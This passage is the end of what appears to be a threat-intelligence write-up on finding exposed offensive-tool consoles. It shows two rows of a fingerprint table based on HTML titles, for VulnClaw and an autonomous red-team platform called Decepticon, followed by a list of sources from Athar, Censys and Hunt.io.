| VulnClaw | HTML title + body | "VulnClaw Web UI"; body contains `#f6f9fe` and `initial-scale=1.0, viewport-fit=cover` |
| Decepticon | HTML title | "Decepticon — Autonomous Red Team Platform" |

## Sources

- [Athar: portable service-fingerprinting rules](https://github.com/Athar-HQ/Athar), source of every console fingerprint and converted query
- [Athar query browser, offensive tools on Censys](https://athar-hq.github.io/Athar/#t=censys&c=offensive-tool)
- [Censys: Open Directory Data and Threats](https://docs.censys.com/docs/platform-open-directory-data-threats)
- [Hunt.io: ARTEX infrastructure in the South Korean financial-sector intrusions](https://hunt.io/blog/artex-south-korea-bank-infrastructure)
- Censys Platform search results and stored host records, collected 14 to 16 December 2026
